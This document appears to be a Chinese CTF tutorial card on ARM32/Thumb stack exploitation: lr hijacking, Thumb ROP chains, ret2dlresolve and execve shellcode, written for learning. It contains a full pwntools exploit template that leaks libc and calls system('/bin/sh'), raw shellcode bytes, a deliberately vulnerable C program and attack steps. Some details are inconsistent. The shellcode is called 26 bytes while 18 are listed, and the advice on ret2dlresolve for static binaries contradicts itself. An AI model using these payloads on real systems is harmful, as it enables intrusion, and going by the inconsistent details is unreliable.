---
title: CTF Pwn - ARM32 / Thumb ROP 与 ret2dlresolve
categories: ["pwn"]
topics:
  - ARM32 调用约定与 lr 劫持
  - Thumb/ARM 状态切换与 gadget +1
  - Thumb gadget 链与栈对齐
  - ret2dlresolve on ARM
  - ARM32 svc 0 shellcode
signals:
  - 二进制 ELF 头 Machine 为 ARM (0x28)
  - checksec 显示 ARM 且返回地址在 lr
  - 溢出后能控制 lr 但不能直接覆盖栈上返回地址
  - gadget 地址需要 +1 才能正常执行
load_when: 目标为 ARM32 架构、涉及 lr 劫持、Thumb gadget 或 ARM 版 ret2dlresolve 时
---

# CTF Pwn - ARM32 / Thumb ROP 与 ret2dlresolve

> **适用版本**：ARMv7-A / ARMv7-R（A32 + T32 指令集）、glibc 2.23–2.35 armhf、binutils 2.34+、pwntools 4.10+
> **最后更新**：2026-12-08
> **覆盖**：ARM32 栈溢出、`lr` 劫持、Thumb ROP 链、`ret2dlresolve`、`svc 0` shellcode、QEMU 调试
> **参考**：ARM Architecture Reference Manual ARMv7-A、azeria-labs ARM 系列教程、pwntools ARM 支持文档

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

ARM32 题目在 CTF 里占比不高，但一旦出现，最大的坑不是漏洞本身，而是**很多人用 x86 的直觉去写 exp**。ARM 的返回地址放在 `lr`（`r14`）而不是栈上，`pop {pc}` 才是控制点；Thumb 与 ARM 靠地址最低位切换；gadget 密度远低于 x86。这三点决定了整条链的构造方式完全不同。

Triage 的第一步永远是确认架构，而不是直接扔进 IDA：

```bash
file ./pwn                 # 应显示 ELF 32-bit LSB, ARM, EABI5
readelf -h ./pwn | grep Machine   # Machine: ARM (0x28)
checksec --file=./pwn
```

如果 `Machine` 是 `AArch64 (0xB7)`，那是 ARM64，本文的大部分内容不适用（ARM64 返回地址在 `x30`，但 gadget 与调用约定完全不同）。

第二步是确认**当前处于 ARM 还是 Thumb 状态**。同一个二进制可以混合两种状态，函数指针的最低位决定跳转后的状态。`readelf -s` 里函数符号的 `st_value` 若为奇数，说明该符号是 Thumb 函数（实际地址要减 1）。

| 题目特征 | 推断 |
| --- | --- |
| `file` 显示 `ELF 32-bit LSB, ARM, EABI5` | ARM32，按本文处理 |
| `Machine: AArch64` | ARM64，换 64 位思路 |
| `checksec` 显示 `NX enabled` + `Canary found` | 不能直接跳栈，需 ROP 或先泄 canary |
| 溢出函数反汇编里 `pop {r4, pc}` 结尾 | 典型 ARM 函数序言/尾声，`pc` 可控即控制流 |
| 溢出后只能覆盖到 `lr` 保存槽 | 正常，ARM 的 `lr` 在栈上有备份，返回时 `pop {pc}` 恢复 |
| gadget 搜索只找到 `pop {r0, pc}` 且地址为偶数 | 可能需 `+1` 切 Thumb 才能用 |
| 二进制静态链接、无 `system` 符号 | 走 `ret2dlresolve` 或 `svc 0` shellcode |
| `RelRO: Partial` 常见 | GOT 可写，优先 `write` GOT 劫持 |
| 二进制动态链接但 libc 未给 | 泄漏 `read`/`write` GOT 后查 libc database |
| 题目给 `qemu-arm` 启动脚本 | 本地复现用 `qemu-arm -L /usr/arm-linux-gnueabihf` |

> 一个高频误判：`checksec` 在 ARM 上对 `PIE` 的判定依赖 `ET_DYN`，但有些交叉编译产物是 `ET_EXEC` 却加载到随机基址（罕见，通常是内核 `randomize_va_space` 与 `qemu` 行为差异），本地通了远程不通时优先怀疑这点。

## 核心知识点

### ARM32 寄存器与调用约定（AAPCS）

AAPCS（ARM Architecture Procedure Call Standard）规定：

- `r0-r3`：前四个整型/指针参数，`r0` 同时是返回值；
- `r4-r8`：被调用者保存（callee-saved），`r9` 平台相关（有时是 `sb`/static base），`r10` 是 `sl`，`r11` 是 `fp`（frame pointer）；
- `r12`：`ip`，过程内临时寄存器（intra-procedure-call scratch）；
- `r13`：`sp`；`r14`：`lr`（link register，存返回地址）；`r15`：`pc`。

关键差异：`bl func` 会把返回地址写入 `lr`，函数序言 `push {r4, lr}`（或 `push {r4-r7, lr}`）把它备份到栈上，尾声 `pop {r4, pc}` 把它弹回 `pc`。所以**栈溢出覆盖到 `lr` 备份槽**时，函数返回即跳转；如果溢出发生在叶子函数（没有 `push {lr}`），则 `lr` 根本不在栈上，必须另找控制点。

AAPCS 还要求**栈 8 字节对齐**（`sp mod 8 == 0` 在公共接口处）。ROP 链里如果 gadget 数量导致 `sp` 偏移 4 字节，调用 libc 函数时可能在 `printf` 内部因 `vldr`/`vstm` 对齐要求崩溃——这是 ARM ROP 最隐蔽的坑之一。

### Thumb 与 ARM 状态切换

CPSR 的 `T` 位（bit 5）决定指令集。切换靠 `bx`/`blx`：

```asm
bx  r3      @ 跳转到 r3，状态由 r3[0] 决定
blx r3      @ 带链接的版本，lr 存返回地址
```

规则：**目标地址 bit0 = 1 → Thumb；bit0 = 0 → ARM**。因此：

- 写 gadget 地址时要 `p32(gadget + 1)` 才能进 Thumb；
- `readelf -s` 里 Thumb 函数的 `st_value` 通常是奇数（已含 bit0）；
- `pop {pc}` 弹出的值同样遵守这条规则——所以栈上放的返回地址必须带正确的最低位。

Thumb 指令是 2 字节或 4 字节（`Thumb-2`），ARM 指令固定 4 字节且要求 4 字节对齐。`ROPgadget` 默认按 ARM 扫描，Thumb 必须显式指定：

```bash
ROPgadget --binary ./pwn --thumb --only "pop|bx|blx|mov|ldm"
ropper --file ./pwn --arch ARM --search "pop {r0, pc}"
```

### gadget 稀缺与替代链

ARM 固定 4 字节指令、寄存器编码受限，gadget 密度大约只有 x86 的 1/5。常见的可用 gadget：

| gadget | 说明 | 备注 |
| --- | --- | --- |
| `pop {r0, pc}` | 设置 `r0` 后跳转 | 最常用，几乎必有 |
| `pop {r0-r3, pc}` | 一次设置四个参数 | 稀有，有则大赚 |
| `pop {r4, pc}` | 只设 callee-saved | 常作为填充 |
| `ldmia sp!, {r0, r1, pc}` | 从栈连续弹 | 等价于多 pop |
| `mov r0, sp; blx r3` | 把栈地址给 `r0` | 传 `"/bin/sh"` 指针时有用 |
| `add sp, #0x10; pop {pc}` | 跳过栈上垃圾 | 调整对齐 |
| `bx lr` | 函数返回 | 可作为链的跳板 |

没有 `pop {r0-r3, pc}` 时，用连续多个 `pop {r0, pc}` 逐个设置，每条 gadget 后面跟"下一个 gadget 地址"，形成**链式跳转**而非连续执行。这会让链变长，但也更灵活。

`ldm`/`stm` 是另一个富矿：`ldmia sp!, {r0, r1, r2, pc}` 一条指令完成四个寄存器的加载与跳转。`stm` 系列还能把寄存器写回内存，配合可写地址可做"把 `sp` 写到某处"的原语。

### ARM 上的 ret2csu 等价物

x86_64 有 `__libc_csu_init` 的两段 gadget 来设置 `rdi/rsi/rdx`，ARM 没有直接对应物（AAPCS 用 `r0-r3`，且编译器生成的序言更简单）。替代方案有三条：

1. **找 `libc` 里的通用 gadget**：`libc` 中常有 `pop {r0, r1, r2, pc}` 或 `mov r0, r7; ...` 之类的片段，直接用 `libc_base + offset`。
2. **用 `ldmia` 链**：`ldmia sp!, {r0-r3, pc}` 若存在，等价于一次设四个参数。
3. **用 `__libc_csu_init` 的 ARM 版**：某些工具链（尤其 glibc 2.23 的 armhf）的 `__libc_csu_init` 里也有 `ldmia sp!, {r4, r5, r6, lr}` + `blx` 的结构，但寄存器映射与 x86 完全不同，需要具体反汇编确认。

最实用的做法是：先确定要调用的 libc 函数（通常是 `system` 或 `execve`），只需要 `r0` 一个参数，那么 `pop {r0, pc}` + `system` 地址就够了。多参数场景（`read(fd, buf, len)`）才需要更复杂的链。

### ret2dlresolve on ARM

`ret2dlresolve` 的核心是伪造 `Elf32_Rel` 与 `Elf32_Sym`，让动态链接器在 `_dl_runtime_resolve` 时解析出任意符号（通常是 `system`）。ARM 与 x86 的差异：

1. **PLT0 的序言不同**。x86 的 `plt0` 是 `push [GOT+4]; jmp [GOT+8]`；ARM 的 PLT0 通常是：
   ```asm
   push {r4, r5}        @ 保存现场，r4/r5 用于传参
   add  r4, pc, #...    @ 计算 GOT 基址
   add  r4, r4, #...    
   ldr  r5, [r4, #...]  @ 取 link_map
   ...
   ```
   具体指令随工具链（`-mthumb` 与否、`--pic` 与否）变化，必须反汇编 `plt[0]` 确认。

2. **`reloc_arg` 的传递方式不同**。x86 上 `reloc_arg` 是 `plt[n]` 压栈的立即数，位于返回地址之上；ARM 上 `reloc_arg` 常通过 `r0` 或栈传，且 `_dl_runtime_resolve` 的入口约定由 `ld.so` 版本决定。实践中更可靠的做法是**直接调用 PLT0 并手工布置栈/寄存器**，而不是复用某个 `plt[n]`。

3. **结构体布局**：`Elf32_Rel` 是 8 字节（`r_offset` 4 + `r_info` 4），`Elf32_Sym` 是 16 字节（`st_name` 4 + `st_value` 4 + `st_size` 4 + `st_info` 1 + `st_other` 1 + `st_shndx` 2）。`r_info = (sym_index << 8) | 0x16`（`R_ARM_JUMP_SLOT` 的类型值是 22，即 `0x16`）。

4. **`st_name` 是相对 `dynstr` 的偏移**，不是绝对地址。伪造时要把 `"system\0"` 写到可写段，再让 `st_name` 指向它相对 `dynstr` 基址的偏移。

由于 ARM 的 `ret2dlresolve` 实现复杂度高，CTF 中出现频率低于 x86，但静态链接 + 无 `system` 的题仍可能用到。pwntools 的 `Ret2dlresolvePayload` 对 ARM 支持有限，通常需要手写。

### ARM32 execve shellcode

Thumb 模式下 26 字节的 `execve("/bin/sh", NULL, NULL)`：

```asm
@ r0 = pointer to "/bin/sh", r7 = 11, svc 0
adr r0, binsh        @ 2 bytes, 取字符串地址（PC 相对）
eor r1, r1, r1       @ 2 bytes, r1 = 0
eor r2, r2, r2       @ 2 bytes, r2 = 0
mov r7, #11          @ 2 bytes, __NR_execve = 11
svc #0               @ 2 bytes
binsh: .asciz "/bin/sh"
```

对应的机器码（Thumb，常见的 26 字节版本）：

```
01 a0 49 40 52 40 0b 27 01 df 2f 62 69 6e 2f 73 68 00
```

注意 `svc #0` 在 ARM 与 Thumb 下的编码不同（ARM 是 `0xef000000`，Thumb 是 `0xdf01`）。如果目标开了 `NX`，shellcode 只能写到可执行段（`.text` 或 `wasm` 类 RWX 区），或者先 `mprotect`。

ARM 的 `mprotect` 系统调用号是 125，`mmap2` 是 192，`open` 是 5，`read` 是 3，`write` 是 4。这些编号与 x86 不同，写 ORW 链时必须用 ARM 的编号。

## 攻击链与解题流程

### Step 1：确认架构与指令集状态

> **目的**：确定 ARM32 vs ARM64，以及目标是 ARM 还是 Thumb 代码为主。
> **命令**：`file ./pwn`；`readelf -h ./pwn | grep -E 'Machine|Entry'`；`readelf -s ./pwn | head -50` 看符号 `st_value` 奇偶；`objdump -d ./pwn | head -40` 看反汇编是 4 字节对齐还是 2 字节。
> **失败分支**：`file` 显示 `ARM aarch64` → 停止本文流程；`objdump` 报 `can't disassemble` → 换 `arm-linux-gnueabihf-objdump`；二进制被 strip 且无动态符号 → 改用 `strings` + 手工识别函数边界。

### Step 2：定位溢出点与控制点

> **目的**：算出到 `lr` 备份槽的偏移，确认返回时执行的是 `pop {..., pc}` 还是 `bx lr`。
> **命令**：`cyclic 200` 喂入，`dmesg | tail` 或 `gdb-multiarch` 看 `pc` 崩溃值；`objdump -d` 找溢出函数的尾声指令。
> **失败分支**：崩溃时 `pc` 不等于 cyclic 的子串 → 说明覆盖到的是 `fp` 或 canary；若开了 canary，先找泄漏点（`printf("%s")` 或 `write` 长度可控）；若尾声是 `bx lr` 且 `lr` 未被溢出覆盖，说明是叶子函数，需换攻击点。

### Step 3：构造 gadget 链

> **目的**：用 `pop {r0, pc}` 等 gadget 设置参数并调用目标函数。
> **命令**：`ROPgadget --binary ./pwn --thumb --only "pop|bx|mov|ldm|add" > gadgets.txt`；`ropper --file ./pwn --arch ARM --search "pop {r0, pc}"`；对每个候选地址确认 `addr % 2 == 1`（Thumb）。
> **失败分支**：找不到 `pop {r0, pc}` → 试 `ldmia sp!, {r0, pc}`、`mov r0, r7; blx r3`；仍无 → 用 `libc` 里的 gadget（需先泄漏基址），或改用 `ret2dlresolve`/shellcode。

### Step 4：泄漏地址（若开 PIE/ASLR）

> **目的**：拿到 libc base 或二进制 base。
> **命令**：Partial RELRO 下用 `write@plt(1, got['read'], 4)` 泄漏；非 PIE 直接读硬编码 GOT 地址；`system` 偏移查 libc database（armhf 的 libc 与 x86 不同，务必用 `libc6_2.31-0ubuntu9_armhf` 这类精确版本）。
> **失败分支**：`write@plt` 被 seccomp 拦 → 改用 `puts`/`printf`；泄漏值看起来像地址但偏移对不上 → 确认是 Thumb 还是 ARM 调用（`blx` 与 `bl` 对 `lr` 的影响不同），以及是否多了一层 PLT。

### Step 5：写入 shellcode 或跳转 system

> **目的**：拿到 shell。
> **命令**：`system("/bin/sh")` 路线用 `pop {r0, pc}` + `binsh_addr` + `system`；shellcode 路线先用 `read(0, writable_addr, len)` 写入，再 `bx` 到该地址（地址 +1 进 Thumb）。
> **失败分支**：`system` 执行后立刻崩 → 检查 `sp` 8 字节对齐；`/bin/sh` 地址含 `\x00` 被截断 → 改用 `sh` 或把字符串写在溢出缓冲区开头并用 `mov r0, sp`；seccomp 只允许 ORW → 走 `open/read/write` 链。

### Step 6：本地 QEMU 验证与远程适配

> **目的**：确认 exp 在 QEMU 与真机/远程行为一致。
> **命令**：`qemu-arm -L /usr/arm-linux-gnueabihf ./pwn`；`qemu-arm -g 1234 ./pwn` + `gdb-multiarch -ex 'target remote :1234'`；`pwntools` 里 `context.arch='arm'`、`context.endian='little'`。
> **失败分支**：QEMU 下通、远程不通 → 检查 libc 版本、`/proc/sys/kernel/randomize_va_space`、以及 QEMU 对未对齐访问的宽容（真机可能 SIGBUS）；`gdb-multiarch` 连不上 → 确认 `-g` 端口未被占用，且 binary 是静态链接（动态链接需 `-L` 指定 sysroot）。

## 常见变体与绕过

| 变体 | 触发条件 | 关键手法 | 备注 |
| --- | --- | --- | --- |
| 纯 Thumb 二进制 | 编译加 `-mthumb` | 所有 gadget 地址 +1，`ROPgadget --thumb` | 地址奇偶是最常见错误源 |
| ARM/Thumb 混合 | 编译器按函数选择 | 逐个函数看 `st_value` 奇偶，链上混用 | `blx` 会自动切换状态 |
| 无 `pop {r0, pc}` | 精简二进制 | 用 `ldmia sp!, {r0, pc}` 或 libc gadget | 先搜 libc 再考虑改链 |
| Full RELRO | 常规加固 | 不能写 GOT，改打 `__free_hook`/栈上返回地址 | glibc ≥ 2.34 改 FSOP |
| 静态链接无 libc | IoT 固件常见 | `ret2dlresolve` 不可用（无动态链接器），走 ROP + `svc 0` | 需要自己找 `svc 0` gadget |
| seccomp ORW | 题目限制 | `open`(5)/`read`(3)/`write`(4) 系统调用号 | 别忘了 ARM 编号与 x86 不同 |
| 栈对齐检查严格 | 调用 libc `printf`/`system` | 用 `add sp, #4` 或插入一个 `pop {r4, pc}` 填充 | `sp % 8 == 0` |
| 有 canary 且无泄漏 | 加固较强 | 爆破 canary（fork server 下可行）或找 `__stack_chk_fail` 劫持 | ARM canary 同样以 `\x00` 结尾 |
| 远程 libc 未知 | 只给二进制 | 泄漏两个 GOT 项后用 libc database 匹配 | armhf 的 libc 版本较少，容易匹配 |

## 工具与脚本模板

| 工具 | 版本 | 用途 |
| --- | --- | --- |
| pwntools | 4.11+ | `context.arch='arm'`，ELF/ROP/交互 |
| ROPgadget | 7.5+ | `--thumb` 扫描 Thumb gadget |
| ropper | 1.13.8+ | `--arch ARM` 搜索与链构造 |
| gdb-multiarch | 12+ | 远程调试 QEMU（`target remote :1234`） |
| gef / pwndbg | 2024.x | ARM 寄存器视图、`vmmap`、`heap` |
| qemu-arm | 7.2+ | 本地运行 ARM32 二进制（`-L` 指定 sysroot） |
| arm-linux-gnueabihf-gcc | 11+ | 交叉编译测试程序与 shellcode |
| checksec | 2.6+ | ARM 保护检查 |
| one_gadget | 1.9+ | 仅 x86 有效，ARM 需手找 |

完整的 Thumb ROP 脚本骨架（模板，未在具体题目验证）：

```python
from pwn import *
context.binary = elf = ELF('./pwn')
context.arch = 'arm'
context.endian = 'little'
context.log_level = 'debug'

libc = ELF('./libc.so.6')          # armhf 版本，务必与远程一致
io = process(['qemu-arm', '-L', '/usr/arm-linux-gnueabihf', './pwn'])

# ---- 1) 偏移：到 lr 备份槽 ----
OFFSET = 0x2c                       # 用 cyclic 实测，不要照抄

# ---- 2) gadget（注意 +1 进 Thumb）----
pop_r0_pc = 0x000105e8 + 1          # pop {r0, pc}
bx_r3     = 0x000106a4 + 1          # bx r3
svc0      = 0x00010710 + 1          # svc #0

# ---- 3) 泄漏 libc（Partial RELRO）----
payload  = b'A' * OFFSET
payload += p32(pop_r0_pc) + p32(1)          # r0 = 1 (stdout)
payload += p32(pop_r0_pc) + p32(elf.got['read'])  # 这里需按实际 gadget 调整
payload += p32(elf.plt['write'])
payload += p32(pop_r0_pc) + p32(0)          # 返回地址占位
io.send(payload)
leak = u32(io.recvn(4))
libc.address = leak - libc.sym['read']
log.success('libc @ %#x' % libc.address)

# ---- 4) 调 system("/bin/sh") ----
binsh = next(libc.search(b'/bin/sh'))
payload  = b'A' * OFFSET
payload += p32(pop_r0_pc) + p32(binsh)
payload += p32(libc.sym['system'] + 1)      # 若 system 是 Thumb 则 +1
io.send(payload)
io.interactive()
```

给 gadget 地址加 1 的辅助函数与对齐检查：

```python
def T(addr):
    """把任意地址转成 Thumb 调用地址（保证 bit0=1）"""
    return addr | 1

def check_align(chain_len_words, base_sp_mod8=0):
    """链中 gadget 数导致 sp 偏移 4 字节时，插入 pop {r4, pc} 填充"""
    if (base_sp_mod8 + chain_len_words * 4) % 8 != 0:
        return True   # 需要插入 4 字节填充
    return False
```

C 侧的最小复现程序（用于本地验证偏移与 gadget）：

```c
// arm-linux-gnueabihf-gcc -mthumb -fno-stack-protector -no-pie -o test test.c
#include <stdio.h>
#include <unistd.h>

void vuln(void) {
    char buf[32];
    read(0, buf, 0x100);   // 溢出点
    write(1, buf, 32);
}

int main(void) {
    setvbuf(stdout, NULL, _IONBF, 0);
    vuln();
    return 0;
}
```

## 易错点与验证

| 易错点 | 现象 | 验证方法 |
| --- | --- | --- |
| gadget 地址忘记 +1 | 跳转后立即 SIGILL 或跑飞 | `gdb` 看 `pc` 值 bit0，Thumb gadget 必须奇数 |
| 误以为返回地址在栈上 | 覆盖了 `fp` 却没控制 `pc` | 反汇编确认尾声是 `pop {..., pc}`，`lr` 才是关键 |
| `ROPgadget` 未加 `--thumb` | 找到的"gadget"是错位的 ARM 指令 | 用 `--thumb` 重新扫描，或 `objdump -D -M force-thumb` |
| 栈未 8 字节对齐 | 调用 `printf`/`system` 时崩在 libc 内部 | `gdb` 里 `p $sp & 7`，必要时插 `pop {r4, pc}` |
| 用 x86 的 syscall 号 | ORW 链全部失败 | ARM: `open=5, read=3, write=4, execve=11, mprotect=125` |
| `svc #0` 编码用错（ARM vs Thumb） | shellcode 执行到 `svc` 处非法指令 | Thumb 是 `01 df`，ARM 是 `00 00 00 ef`（小端） |
| libc 版本用 x86 的 | 偏移全错，泄漏算出负数 | 用 `armhf` 的 libc，`file libc.so.6` 确认 `ARM` |
| QEMU 与真机未对齐访问差异 | 本地通、远程 SIGBUS | 避免 `ldr` 未对齐地址，或改用 `ldrb` 拼装 |
| `ret2dlresolve` 的 `reloc_arg` 算错 | 链接器报 `symbol lookup error` | 反汇编 `plt[0]` 确认参数传递方式，手算 `r_info` |
| 远程 fork server 地址漂移 | 第一次泄漏有效，第二次失效 | 同一连接内完成泄漏 + 利用 |

## 进阶方向

- 研究 ARM 的 `sigreturn` oriented programming（SROP）：ARM 的 `sigreturn` 系统调用号是 119，`rt_sigreturn` 的 `sigframe` 布局与 x86 不同，可构造全寄存器控制。
- 深入 `_dl_runtime_resolve` 在 ARM 上的实现（`sysdeps/arm/dl-trampoline.S`），理解 `r4/r5` 保存与 `reloc_arg` 的真实传递路径，手写不依赖 pwntools 的 `ret2dlresolve`。
- 学习 ARM 的 `ldm/stm` 多寄存器传输语义（`^` 后缀、`!` 写回），构造"一次写多个寄存器到内存"的强原语。
- 研究 IoT 固件中常见的 ARM 静态链接二进制 + `uclibc`，其 `__uClibc_main` 与 glibc 的初始化链不同，`atexit` 劫持点也不同。
- 尝试在 QEMU user-mode 下复现 `CVE-2020-*` 系列的 ARM 内核/驱动漏洞，理解 `qemu-arm` 与真实内核在 `mmap` 布局上的差异。

## 参考来源

1. [ARM Architecture Reference Manual ARMv7-A (DDI 0406E)](https://developer.arm.com/documentation/ddi0406/latest/) — 访问于 2026-12-08
2. [azeria-labs ARM 汇编与 ROP 教程](https://azeria-labs.com/writing-arm-assembly-part-1/) — 访问于 2026-12-08
3. [azeria-labs - ARM 栈溢出与 ROP](https://azeria-labs.com/arm-stack-overflow-and-rop/) — 访问于 2026-12-08
4. [pwntools 官方文档 - context.arch](https://docs.pwntools.com/en/stable/pwnlib/context.html) — 访问于 2026-12-08
5. [ROPgadget 项目仓库](https://github.com/JonathanSalwan/ROPgadget) — 访问于 2026-12-08
6. [ropper 项目仓库](https://github.com/sashs/Ropper) — 访问于 2026-12-08
7. [QEMU 用户模式文档](https://www.qemu.org/docs/master/user/main.html) — 访问于 2026-12-08
8. [CTF Wiki - ret2dlresolve](https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/advanced-rop/ret2dlresolve/) — 访问于 2026-12-08
